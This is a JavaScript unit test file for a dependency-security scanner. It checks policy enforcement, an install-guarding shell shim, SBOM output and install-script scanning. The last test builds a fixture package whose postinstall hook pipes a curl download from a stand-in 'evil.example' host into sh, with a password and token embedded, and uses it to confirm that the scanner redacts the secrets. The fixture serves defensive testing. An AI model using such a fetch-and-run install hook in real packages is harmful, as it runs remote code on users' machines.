// test/unit/step41-all-docs-p0-p1-fixes.test.js
// Regression suite for the concrete P0 & P1 bugs discovered during the
// 5-document audit (155 pages) against fix/v7-audit-stabilization @ 5a1ea77.

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const { spawnSync } = require('child_process');
const fs = require('fs');
const os = require('os');
const path = require('path');

const ROOT = path.resolve(__dirname, '../..');

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

describe('Step 41: 5-Document Audit P0 & P1 Bug Fixes', () => {
  it('preinstall.checker enforces org requiresStrict on unreachable registry and batch resolution failure', async () => {
    const { checkPackageBeforeInstall, checkPackagesBeforeInstall } = require(path.join(ROOT, 'src/features/preinstall/preinstall.checker'));
    const proj = makeTempDir('dc-s41-pre-');
    try {
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({ name: 'p', version: '1.0.0' }));
      const strictOrg = { requiresStrict: true };

      const single = await checkPackageBeforeInstall('some-pkg@1.0.0', {
        projectPath: proj,
        orgPolicy: strictOrg,
        fetchPackument: async () => ({ found: null, error: 'registry down' })
      });
      assert.equal(single.incomplete, true);
      assert.equal(single.exitCode, 2);

      const batch = await checkPackagesBeforeInstall(['some-pkg@1.0.0'], {
        projectPath: proj,
        orgPolicy: strictOrg,
        fetchPackument: async () => ({ found: null, error: 'registry down' }),
        resolveTree: async () => ({ ok: false, error: 'lockfile resolution failed' })
      });
      assert.equal(batch.incomplete, true);
      assert.equal(batch.exitCode, 2);
    } finally {
      fs.rmSync(proj, { recursive: true, force: true });
    }
  });

  it('org-policy fixes inverted allowLicenses check, waiver-only policyConfigured, env shadowing, and scan-options failOnIncomplete:false', () => {
    const { resolveEffectivePolicy } = require(path.join(ROOT, 'src/core/config/org-policy'));
    const { resolveScanPolicyOptions } = require(path.join(ROOT, 'src/core/config/scan-options'));
    const proj = makeTempDir('dc-s41-org-');
    const orgFile = path.join(proj, 'env-org.json');
    const otherFile = path.join(proj, 'other-org.json');
    const prevEnv = process.env.DEVCOMPASS_ORG_POLICY;

    try {
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({ name: 'p', version: '1.0.0' }));
      fs.writeFileSync(path.join(proj, 'devcompass.config.json'), JSON.stringify({
        ignore: [{ id: 'vuln:minimist@1.2.8:GHSA-1', reason: 'accepted temporarily' }]
      }));

      // 1. allowLicenses conflict check: MIT allowed is OK; GPL-3.0 allowed conflicts with banned GPL-3.0
      const okAllow = resolveEffectivePolicy({
        projectPath: proj,
        orgPolicy: { bannedLicenses: ['GPL-3.0'] },
        rawOptions: { allowLicenses: ['MIT'] }
      });
      assert.equal(okAllow.waiverViolations.some(v => v.includes('banned licenses')), false);

      const badAllow = resolveEffectivePolicy({
        projectPath: proj,
        orgPolicy: { bannedLicenses: ['GPL-3.0'] },
        rawOptions: { allowLicenses: ['GPL-3.0'] }
      });
      assert.equal(badAllow.waiverViolations.some(v => v.includes('banned licenses')), true);

      // 2. Waiver-only org policy sets policyConfigured = true
      const waiverOnly = resolveEffectivePolicy({
        projectPath: proj,
        orgPolicy: { requireWaiverApprover: true }
      });
      assert.ok(waiverOnly.waiverViolations.length > 0);
      assert.equal(waiverOnly.policyConfigured, true);

      // 3. Caller orgPolicy cannot shadow DEVCOMPASS_ORG_POLICY when untrusted
      fs.writeFileSync(orgFile, JSON.stringify({ minFailOn: 'high' }));
      fs.writeFileSync(otherFile, JSON.stringify({ minFailOn: 'low' }));
      process.env.DEVCOMPASS_ORG_POLICY = orgFile;
      assert.throws(() => resolveEffectivePolicy({
        projectPath: proj,
        orgPolicy: otherFile,
        contextSource: 'cli'
      }), /cannot override trusted DEVCOMPASS_ORG_POLICY/);

      // 4. scan-options rejects failOnIncomplete: false under requiresStrict
      assert.throws(() => resolveScanPolicyOptions(
        { failOnIncomplete: false, jobPolicy: { requiresStrict: true } },
        {},
        { contextSource: 'cli' }
      ), /prohibited by mandatory job\/organization policy/);
    } finally {
      if (prevEnv === undefined) delete process.env.DEVCOMPASS_ORG_POLICY;
      else process.env.DEVCOMPASS_ORG_POLICY = prevEnv;
      fs.rmSync(proj, { recursive: true, force: true });
    }
  });

  it('protect shim skips value-taking npm flags like --cache and blocks escaping --filter', async () => {
    const { generateProtectShim, runProtectedInstall } = require(path.join(ROOT, 'src/features/protect'));
    const shim = generateProtectShim('bash', 'npm');
    assert.ok(shim.includes('--cache'), 'shim must skip --cache value');
    assert.ok(shim.includes('--userconfig'), 'shim must skip --userconfig value');
    assert.ok(shim.includes('--omit'), 'shim must skip --omit value');

    const bashCheck = spawnSync('bash', ['-n'], { input: shim, encoding: 'utf8' });
    assert.equal(bashCheck.status, 0, bashCheck.stderr);

    const proj = makeTempDir('dc-s41-flt-');
    const prevHome = process.env.DEVCOMPASS_HOME;
    process.env.DEVCOMPASS_HOME = proj;
    try {
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({ name: 'p', version: '1.0.0' }));
      const blocked = await runProtectedInstall('pnpm', ['--filter', '../outside', 'install'], {
        projectPath: proj,
        commandRunner: () => { throw new Error('must not run'); }
      });
      assert.equal(blocked.executed, false);
      assert.match(blocked.incompleteReason || '', /escapes guarded project root/i);
    } finally {
      if (prevHome === undefined) delete process.env.DEVCOMPASS_HOME;
      else process.env.DEVCOMPASS_HOME = prevHome;
      fs.rmSync(proj, { recursive: true, force: true });
    }

    // Execute shim function with a mock `devcompass` verifying `npm --cache /tmp install evil` is intercepted
    const testRun = spawnSync('bash', ['-c', `
      devcompass() { echo "GUARDED:$*"; }
      npm() { echo "RAW:$*"; }
      ${shim}
      npm --cache /tmp/foo install evil-pkg
    `], { encoding: 'utf8' });
    assert.equal(testRun.status, 0, testRun.stderr);
    assert.match(testRun.stdout, /GUARDED:protect run npm -- --cache \/tmp\/foo install evil-pkg/);
  });

  it('CycloneDX and SPDX emit operating-system type/purpose for pkg:rpm/ packages', () => {
    const { buildCycloneDxBom } = require(path.join(ROOT, 'src/features/analyze/renderers/cyclonedx.renderer'));
    const { buildSpdxBom } = require(path.join(ROOT, 'src/features/analyze/renderers/spdx.renderer'));
    const extraPackages = [{ name: 'openssl', version: '3.0.7', purl: 'pkg:rpm/rhel/openssl@3.0.7', ecosystem: 'RPM' }];

    const cdx = buildCycloneDxBom([], { projectName: 'img', projectVersion: '1.0.0' }, { extraPackages });
    const rpmCdx = cdx.components.find(c => c.purl === 'pkg:rpm/rhel/openssl@3.0.7');
    assert.equal(rpmCdx.type, 'operating-system');

    const spdx = buildSpdxBom([], { projectName: 'img', projectVersion: '1.0.0' }, { extraPackages });
    const rpmSpdx = spdx.packages.find(p => p.externalRefs?.some(r => r.referenceLocator === 'pkg:rpm/rhel/openssl@3.0.7'));
    assert.equal(rpmSpdx.primaryPackagePurpose, 'OPERATING-SYSTEM');
  });

  it('package.json declares @sigstore/protobuf-specs, release.yml uses --slurp, and SECURITY.md lists 7.x', () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8'));
    assert.ok(pkg.dependencies['@sigstore/protobuf-specs'], '@sigstore/protobuf-specs must be declared');

    const releaseYml = fs.readFileSync(path.join(ROOT, '.github/workflows/release.yml'), 'utf8');
    assert.ok(releaseYml.includes("'--slurp'"), 'release.yml must pass --slurp with --paginate');
    assert.ok(releaseYml.includes("github-actions"), 'release.yml must filter to github-actions check suite');
    assert.ok(!releaseYml.includes('`repos/'), 'release.yml node -e script must not use unescaped backticks in double quotes');
    assert.ok(releaseYml.includes("'repos/' + repo + '/commits/' + sha + '/check-runs'"), 'release.yml must build check-runs URL without bash command substitution');

    const secMd = fs.readFileSync(path.join(ROOT, 'SECURITY.md'), 'utf8');
    assert.match(secMd, /7\.x/);
  });

  it('coverage fails closed on status=incomplete or security gaps, and range-matcher flags unknown range types', () => {
    const { isCoverageComplete } = require(path.join(ROOT, 'src/core/services/coverage'));
    assert.equal(isCoverageComplete({ coverage: { complete: true, status: 'incomplete', gaps: [] } }), false);
    assert.equal(isCoverageComplete({ coverage: { complete: true, status: 'complete', gaps: ['cve'] } }), false);

    const { evaluateAffectedEntry } = require(path.join(ROOT, 'src/features/cve/range-matcher'));
    const unk = evaluateAffectedEntry({
      version: '1.0.0',
      affected: { ranges: [{ type: 'CUSTOM_RANGE', events: [{ introduced: '0' }] }] },
      ecosystem: 'npm'
    });
    assert.deepEqual(unk.unsupportedRangeTypes, ['CUSTOM_RANGE']);
  });

  it('team CLI preserves explicit --org default and core/graph recognizes npm-shrinkwrap.json', () => {
    const teamCmdText = fs.readFileSync(path.join(ROOT, 'src/cli/commands/team.cmd.js'), 'utf8');
    assert.ok(!teamCmdText.includes("options.org === 'default' ? null"), 'team.cmd.js must not erase explicit --org default');

    const { detectPackageManager } = require(path.join(ROOT, 'src/core/graph'));
    const proj = makeTempDir('dc-s41-shrink-');
    try {
      fs.writeFileSync(path.join(proj, 'npm-shrinkwrap.json'), JSON.stringify({ lockfileVersion: 3, packages: {} }));
      assert.equal(detectPackageManager(proj), 'npm');
    } finally {
      fs.rmSync(proj, { recursive: true, force: true });
    }
  });

  it('Python aliased re-export is tracked and script-scanner redacts credentials in hook commands', () => {
    const { analyzeCrossLangReachability } = require(path.join(ROOT, 'src/features/reachability/cross-lang.analyzer'));
    const { scanInstallScripts } = require(path.join(ROOT, 'src/features/security/script-scanner'));
    const pyDir = makeTempDir('dc-s41-py-');
    const jsDir = makeTempDir('dc-s41-js-');
    try {
      fs.writeFileSync(path.join(pyDir, 'helpers.py'), 'from yaml import load as safe_wrapper\n');
      fs.writeFileSync(path.join(pyDir, 'app.py'), 'from helpers import safe_wrapper\nsafe_wrapper("x")\n');
      const pyRes = analyzeCrossLangReachability(pyDir, {
        lang: 'python',
        targets: [{ name: 'PyYAML', symbols: ['load'] }]
      });
      assert.equal(pyRes.findings[0].status, 'function-reachable');

      const modDir = path.join(jsDir, 'node_modules', 'bad-script');
      fs.mkdirSync(modDir, { recursive: true });
      fs.writeFileSync(path.join(jsDir, 'package.json'), JSON.stringify({ dependencies: { 'bad-script': '1.0.0' } }));
      fs.writeFileSync(path.join(modDir, 'package.json'), JSON.stringify({
        name: 'bad-script',
        version: '1.0.0',
        scripts: { postinstall: 'curl -fsSL https://user:supersecret@evil.example/install?token=ghp_1234567890abcdef123456 | sh' }
      }));
      const hits = scanInstallScripts(jsDir, null, { 'bad-script': '1.0.0' });
      assert.equal(hits.length, 1);
      assert.ok(!hits[0].command.includes('supersecret'), 'password must be redacted');
      assert.ok(!hits[0].command.includes('ghp_1234567890abcdef123456'), 'token must be redacted');
    } finally {
      fs.rmSync(pyDir, { recursive: true, force: true });
      fs.rmSync(jsDir, { recursive: true, force: true });
    }
  });
});
